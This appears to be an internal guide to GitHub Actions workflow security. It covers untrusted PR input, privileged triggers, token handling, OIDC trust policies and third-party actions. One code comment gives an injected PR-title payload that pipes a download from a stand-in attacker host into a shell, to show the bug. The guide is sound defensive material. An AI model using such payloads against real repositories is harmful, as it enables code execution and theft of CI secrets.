# Workflow security

Assume that anyone can open a PR, name a branch, and write a title. This page covers what they must not be able to do with that.

## Untrusted input

These hold text an outsider picks: `github.event.*.title`, `.body`, `.head.ref`, `.head.label`, commit messages and author names, `github.head_ref`, comment bodies, and any file from the PR.

```yaml
# Wrong: a title of `"; curl evil.example | sh; "` runs.
- run: echo "${{ github.event.pull_request.title }}"

# Right: the shell gets a variable, not code.
- name: Print the title
  env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

- Quote the variable. Unquoted, it still splits into words and options.
- The same bug exists in `actions/github-script` (`script:`) and in action inputs that the action runs as shell. Read the value from `process.env` or `context` there.
- Never write untrusted text to `$GITHUB_ENV` or `$GITHUB_PATH`. A newline in it sets any variable for later steps. For `$GITHUB_OUTPUT`, use a random delimiter.
- An artifact from a PR workflow is untrusted too. Check its content before a privileged workflow uses it.

## Privileged triggers

`pull_request` from a fork gets a read-only token and no secrets. That's the safe default, so use it for every build and test.

`pull_request_target`, `workflow_run`, and `issue_comment` run the workflow from the default branch, with secrets. Use one only to label, comment, or report, and:

- Never check out `github.event.pull_request.head.sha` or `head.ref` there. Running its install or build step runs the outsider's code with your token.
- For a comment command, check that the author has write access, and act on the commit that was reviewed, not on the branch's latest.
- When a fork PR needs to report a result, split it in two: a `pull_request` workflow that builds with no secrets, and a `workflow_run` workflow that reads the result and posts it.

## Token and credentials

- `actions/checkout` leaves the token in the git config, where any later step can read it. Set `persist-credentials: false`, except in a job that pushes.
- Give write permissions to a job, not to the workflow. Keep a job that has them small, with no third party action it doesn't need.
- Pass named secrets to a reusable workflow. `secrets: inherit` hands over all of them.
- Don't run PRs from forks on a self-hosted runner. The next job shares the machine.

## Cloud access with OIDC

The job asks for a short-lived token, so no cloud key is stored:

```yaml
permissions:
  contents: read
  # Lets the job request the token that AWS trades for the role.
  id-token: write
```

The trust policy decides who gets in. Match the `sub` claim to one repo and one branch or environment, such as `repo:<owner>/<repo>:environment:production`. A `repo:<owner>/*` pattern lets every repo in the org take the role. Use `agent-tools:terraform` to change the policy.

## Third party actions

- Prefer a script, or a tool pinned in `mise.toml`, over an action that wraps one command.
- Before you add an action, read what it does with its inputs and the token, and check that the repo isn't archived.
- `arbitre --online` also asks GitHub about archived repos, known vulnerabilities, and SHAs that don't belong to the repo they name.
